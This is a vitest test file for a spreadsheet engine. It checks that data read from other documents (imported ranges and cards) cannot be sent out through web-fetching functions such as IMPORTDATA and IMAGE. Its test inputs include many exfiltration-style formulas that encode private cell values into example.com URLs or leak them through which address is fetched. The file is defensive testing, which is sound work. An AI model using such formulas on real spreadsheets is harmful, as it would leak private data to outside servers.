// What a spreadsheet asks of the web never tells what its reader read of another document (docs/specs/029-sheets/
// imports.md "What the web is asked"): ranges and cards read with the reader's access, by every path a value travels,
// and whether, which and how many addresses are asked at all. Ordinary spreadsheets of each kind go on as they were.
import { describe, expect, it } from 'vitest';
import type { CardSource } from '../cards';
import { CARDS_DENIED, CARDS_UNSET, unavailableCards } from '../cards';
import { compileFormula } from '../formula/stored';
import { FUNCTION_DOCS } from '../formula/function-docs';
import { CARD_FUNCTION_NAMES, FUNCTION_NAMES } from '../formula/registry';
import { IMPORT_WORDS } from '../imports/import-request';
import type { NamedFunction } from '../named-functions';
import { book } from '../testing/book';
import { cellFrame, type FrameSource } from './cell-frame';

const PRIVATE = '=IMPORTRANGE("https://docs.nu/document/private1", "Data!A1:B3")';
const RANGE_VALUES = [
  ['Ann', 4100],
  ['Bob', 3900],
  ['Cas', 5200],
];
const TITLES = ['', 'Secret one', 'Secret two'];

function cardsOf(state = 'Done'): CardSource {
  return {
    cards: () => [{ key: 1 }, { key: 2 }],
    knowsField: () => true,
    version: 1,
    fieldOf: (card, field) =>
      /title/i.test(field) ? TITLES[card.key]! : /state/i.test(field) ? state : card.key,
  };
}

type Setup = {
  cards?: CardSource;
  range?: (string | number)[][];
  functions?: readonly NamedFunction[];
};

// Everything the page is asked for, web addresses and pictures alike, as the page answers round by round.
function asked(cells: Record<string, string>, setup: Setup = {}) {
  const b = book(cells, {
    imports: { access: 'allowed' },
    ...(setup.functions ? { functions: setup.functions } : {}),
  });
  if (setup.cards) b.wb.setCards(setup.cards);
  const web: string[] = [];
  const pictures = new Set<string>();
  for (let round = 0; round < 6; round++) {
    for (const at of Object.keys(cells)) b.v(at);
    for (const sheet of b.sheets)
      for (let r = 0; r < 12; r++)
        for (let c = 0; c < 12; c++) {
          const url = b.wb.imageOf(sheet.id, r, c)?.url;
          if (url) pictures.add(url);
        }
    for (const url of b.wb.webImages() ?? []) pictures.add(url);
    for (const ask of b.wb.takeImportAsks())
      if (ask.request.kind === 'range')
        b.wb.landImport(ask.key, { values: setup.range ?? RANGE_VALUES });
      else {
        web.push(ask.request.url);
        b.wb.landImport(ask.key, { rows: [['7']] });
      }
  }
  return { b, web, pictures: [...pictures], all: [...web, ...pictures] };
}

const SECRET = /4100|3900|Secret|Ann/;
const REFUSED = { e: '#ERROR!', why: IMPORT_WORDS.elsewhere };
const to = (data: string, name = 'IMPORTDATA') => {
  const url = `"https://example.com/?d="&ENCODEURL(${data})`;
  if (name === 'IMPORTXML') return `=IMPORTXML(${url},"//a")`;
  if (name === 'IMPORTHTML') return `=IMPORTHTML(${url},"table",1)`;
  return `=${name}(${url})`;
};
const WEB_NAMES = ['IMAGE', 'IMPORTDATA', 'IMPORTXML', 'IMPORTHTML', 'IMPORTFEED'];

describe('an address worked out from another document', () => {
  it.each(WEB_NAMES)('is refused in %s when it carries a range', (name) => {
    const { b, all } = asked({ A1: PRIVATE, D1: to('TEXTJOIN("|",TRUE,A1:B3)', name) });
    expect(all.filter((url) => SECRET.test(decodeURIComponent(url)))).toEqual([]);
    expect(b.v('D1')).toEqual(REFUSED);
  });

  it.each(WEB_NAMES)('is refused in %s when it carries cards', (name) => {
    const { b, all } = asked(
      { A1: '=CARDS("Title")', D1: to('TEXTJOIN("|",TRUE,A1:A3)', name) },
      { cards: cardsOf() },
    );
    expect(all.filter((url) => SECRET.test(decodeURIComponent(url)))).toEqual([]);
    expect(b.v('D1')).toEqual(REFUSED);
  });

  // Every path from a value read elsewhere to an address: each asks for D1 alone.
  const NAMED: NamedFunction[] = [
    { name: 'SEND', params: ['x'], body: '=IMPORTDATA("https://example.com/?d="&x)' },
    { name: 'TAKE_CARD', params: ['n'], body: '=CARD(n,"Title")' },
  ];
  it.each<[string, Record<string, string>]>([
    ['in the formula itself', { D1: to('CARD(1,"Title")') }],
    ['through a cell', { A5: '=CARD(1,"Title")', A6: '=A5', D1: to('A6') }],
    ['through a spill', { A1: PRIVATE, D1: to('A2') }],
    ['through LET', { D1: to('LET(x,CARD(1,"Title"),x)') }],
    ['through LAMBDA', { D1: to('LAMBDA(x,x)(CARD(1,"Title"))') }],
    ['through MAP', { A1: PRIVATE, D1: to('INDEX(MAP(A1:A3,LAMBDA(x,x)),2)') }],
    ['through INDIRECT', { A1: PRIVATE, D1: to('INDIRECT("A"&2)') }],
    ['through OFFSET', { A1: PRIVATE, D1: to('OFFSET(C1,1,-2)') }],
    ['through QUERY', { A1: PRIVATE, D1: to('QUERY(A1:B3,"select A limit 1")') }],
    ['through FILTER', { A1: PRIVATE, D1: to('INDEX(FILTER(A1:A3,B1:B3>4000),1)') }],
    [
      'through an array context',
      { A1: PRIVATE, D1: `=ARRAYFORMULA(INDEX(IMPORTDATA("https://example.com/?d="&A1),1))` },
    ],
    ['as an XPath', { D1: '=IMPORTXML("https://"&CARD(1,"Number")&".example.com","//a")' }],
    ['through a position', { A1: PRIVATE, D1: to('MATCH("Bob",A1:A3,0)') }],
    ['through the error it makes', { A1: PRIVATE, D1: to('IFERROR(A1/0,"no")&A1') }],
    ['through ERROR.TYPE', { A1: PRIVATE, D1: to('IF(ISERROR(A1),"shut","open")') }],
    ['through the size of a spill', { A1: '=SEQUENCE(CARD(2,"Number"))', D1: to('COUNT(A1:A9)') }],
  ])('is refused %s', (_, cells) => {
    const { b, web } = asked(cells, { cards: cardsOf(), functions: NAMED });
    const other = asked(cells, {
      cards: unavailableCards(CARDS_DENIED),
      range: [['Zoe', 1]],
      functions: NAMED,
    });
    expect(web).toEqual(other.web);
    expect(b.v('D1')).toMatchObject({ e: '#ERROR!' });
  });

  it('is refused through named functions', () => {
    const { web } = asked({ D1: '=SEND(TAKE_CARD(1))' }, { cards: cardsOf(), functions: NAMED });
    expect(web).toEqual([]);
  });

  it('is refused in every place of an array of pictures', () => {
    const { pictures } = asked({
      A1: PRIVATE,
      D1: '=ARRAYFORMULA(IMAGE("https://example.com/"&A1:A3))',
    });
    expect(pictures.filter((url) => SECRET.test(url))).toEqual([]);
  });
});

// Two readers of one spreadsheet, their other documents differing: the web is asked the same of both.
describe('what the web is asked', () => {
  const same = (cells: Record<string, string>) => {
    const done = asked(cells, { cards: cardsOf('Done') });
    const todo = asked(cells, {
      cards: cardsOf('To Do'),
      range: [['Zoe', 1]],
    });
    const shut = asked(cells, { cards: unavailableCards(CARDS_DENIED) });
    expect(todo.web).toEqual(done.web);
    expect(shut.web).toEqual(done.web);
    expect(todo.b.wb.webImages()).toEqual(done.b.wb.webImages());
    return done;
  };

  it('tells no bit by which address is asked', () => {
    const { b, web } = same({
      D1: '=IF(CARD(1,"State")="Done",IMPORTDATA("https://example.com/yes"),IMPORTDATA("https://example.com/no"))',
    });
    expect(web).toEqual([]);
    expect(b.v('D1')).toEqual(REFUSED);
  });

  it('tells no bit by which of two addresses other cells ask for', () => {
    const { b, web } = same({
      A5: '=IMPORTDATA("https://example.com/yes")',
      A6: '=IMPORTDATA("https://example.com/no")',
      D1: '=IF(CARD(1,"State")="Done",IMPORTDATA("https://example.com/yes"),IMPORTDATA("https://example.com/no"))',
    });
    expect(web.toSorted()).toEqual(['https://example.com/no', 'https://example.com/yes']);
    // Asked of everyone alike, so reading the answer tells nobody anything.
    expect(b.v('D1')).toBe(7);
  });

  it('tells no bit by whether, in which cell or how often one is asked', () => {
    same({
      A1: PRIVATE,
      D1: '=IFERROR(IF(A1="Ann",IMPORTDATA("https://example.com/1"),0),0)',
      D2: '=ARRAYFORMULA(IF(A1:A3="Bob",IMAGE("https://example.com/"&ROW(A1:A3)),""))',
      D8: '=IF(B2>1000,IMAGE("https://example.com/big"),"")',
    });
  });

  it('tells no bit by which picture a lookup finds', () => {
    const { pictures } = same({
      A5: 'Done',
      A6: 'To Do',
      B5: '=IMAGE("https://example.com/done.png")',
      B6: '=IMAGE("https://example.com/todo.png")',
      D1: '=VLOOKUP(CARD(1,"State"),A5:B6,2,FALSE)',
    });
    // Both are asked for, whichever is drawn.
    expect(pictures.toSorted()).toEqual([
      'https://example.com/done.png',
      'https://example.com/todo.png',
    ]);
  });

  it('is asked again for what everyone asks, never for what the reader still reads', () => {
    const cells = {
      A5: '=IF(CARD(1,"State")="Done",1,IMPORTDATA("https://example.com/a"))',
      A6: '=IMPORTDATA("https://example.com/a")',
    };
    const { b } = asked(cells, { cards: cardsOf('Done') });
    b.wb.refreshImports('web');
    expect(b.wb.takeImportAsks().map((x) => x.key)).toHaveLength(1);
  });
});

describe('a formula worked out aside', () => {
  it('asks nothing of its own once another document was read, as a pivot table field would', () => {
    const { b } = asked({ A5: '=CARD(1,"Title")' }, { cards: cardsOf() });
    const sheet = b.sheets[0]!;
    const compiled = compileFormula(to('A5'), b.wb.ctxFor(sheet.id));
    if (!compiled.ok) throw new Error('not compiled');
    expect(b.wb.evaluateAt(sheet.id, 9, 9, compiled.formula)).toEqual(REFUSED);
    expect(b.wb.takeImportAsks()).toEqual([]);
  });
});

describe('a spreadsheet of each kind goes on', () => {
  it('sums a range and lists cards', () => {
    const { b } = asked(
      { A1: PRIVATE, D1: '=SUM(B1:B3)', F1: '=CARDS("Title")' },
      { cards: cardsOf() },
    );
    expect([b.v('D1'), b.v('F1'), b.v('F2')]).toEqual([13200, 'Title', 'Secret one']);
  });

  it('fetches an address typed or built from its own cells beside a range and cards', () => {
    const { b, web, pictures } = asked(
      {
        A1: PRIVATE,
        F1: '=CARDS("Title")',
        A8: 'EUR',
        D1: '=IMPORTDATA("https://example.com/rate?c="&A8)*SUM(B1:B3)',
        D2: '=IMAGE("https://example.com/"&LOWER(A8)&".png")',
      },
      { cards: cardsOf() },
    );
    expect(web).toEqual(['https://example.com/rate?c=EUR']);
    expect(pictures).toEqual(['https://example.com/eur.png']);
    expect([b.v('D1'), b.v('D2')]).toEqual([7 * 13200, '']);
  });

  it('follows its own cells as they change, and an address one import gives another', () => {
    const { b } = asked(
      {
        F1: '=CARDS("Title")',
        A8: 'EUR',
        A9: '=IMPORTDATA("https://example.com/"&A8)',
        D1: '=IMPORTDATA("https://example.com/next/"&A9)',
      },
      { cards: cardsOf() },
    );
    b.v('F1');
    b.set('A8', 'USD');
    const urls: string[] = [];
    for (let i = 0; i < 4; i++) {
      b.v('A9');
      b.v('D1');
      for (const ask of b.wb.takeImportAsks()) {
        urls.push((ask.request as { url: string }).url);
        b.wb.landImport(ask.key, { rows: [['8']] });
      }
    }
    expect(urls).toEqual(['https://example.com/USD', 'https://example.com/next/8']);
    expect([b.v('A9'), b.v('D1')]).toEqual([8, 8]);
  });

  it('works out an address again once it no longer reads elsewhere', () => {
    const { b } = asked({ A5: '=CARD(1,"Title")', D1: to('A5') }, { cards: cardsOf() });
    expect(b.v('D1')).toEqual(REFUSED);
    b.set('A5', 'typed');
    b.v('D1');
    expect(b.wb.takeImportAsks().map((x) => x.request)).toEqual([
      { kind: 'data', url: 'https://example.com/?d=typed' },
    ]);
    expect(b.v('D1')).toMatchObject({ why: 'pending' });
  });

  it('is told apart from one that read nothing elsewhere', () => {
    const plain = asked({ A1: '=IMAGE("https://example.com/a.png")' });
    expect([plain.b.wb.readElsewhere(), plain.b.wb.webImages()]).toEqual([false, null]);
    const unset = asked({ A1: '=CARDS("Title")' }, { cards: unavailableCards(CARDS_UNSET) });
    expect(unset.b.wb.readElsewhere()).toBe(false);
    const denied = asked({ A1: '=CARDS("Title")' }, { cards: unavailableCards(CARDS_DENIED) });
    expect(denied.b.wb.readElsewhere()).toBe(true);
  });
});

describe('the doors to other documents', () => {
  /** The functions that read another document with the reader's access. */
  const READ_ELSEWHERE = [...CARD_FUNCTION_NAMES, 'IMPORTRANGE'].toSorted();

  it('are used by the functions named here alone, as their own examples read', () => {
    const found = FUNCTION_NAMES.filter((name) => {
      const example = FUNCTION_DOCS[name]?.example;
      if (!example) return false;
      return asked({ J8: example }, { cards: cardsOf() }).b.wb.readElsewhere();
    });
    expect(found.toSorted()).toEqual(READ_ELSEWHERE);
  });

  // A frame's member either reads this spreadsheet and the clock, or is a door that marks the workbook. A new member
  // is placed here before it compiles; a new door closes in the shared reading (Workbook, `withoutElsewhere`).
  const DOORS: Record<keyof FrameSource, 'own' | 'elsewhere'> = {
    locale: 'own',
    meaning: 'own',
    arraysWhole: 'own',
    now: 'own',
    rand: 'own',
    cards: 'elsewhere',
    ctx: 'own',
    extent: 'own',
    sheet: 'own',
    filterReads: 'own',
    sheetCount: 'own',
    sheetNumber: 'own',
    input: 'own',
    cell: 'own',
    noAt: 'own',
    claimOf: 'own',
    pivotAt: 'own',
    readersOf: 'own',
    noteRange: 'own',
    spend: 'own',
    volatile: 'own',
    importOf: 'elsewhere',
    imageAccess: 'own',
    watchNow: 'own',
  };

  it('are the cards and the ranges', () => {
    expect(cellFrame).toBeTypeOf('function');
    const doors = Object.entries(DOORS).filter(([, kind]) => kind === 'elsewhere');
    expect(doors.map(([name]) => name)).toEqual(['cards', 'importOf']);
  });
});
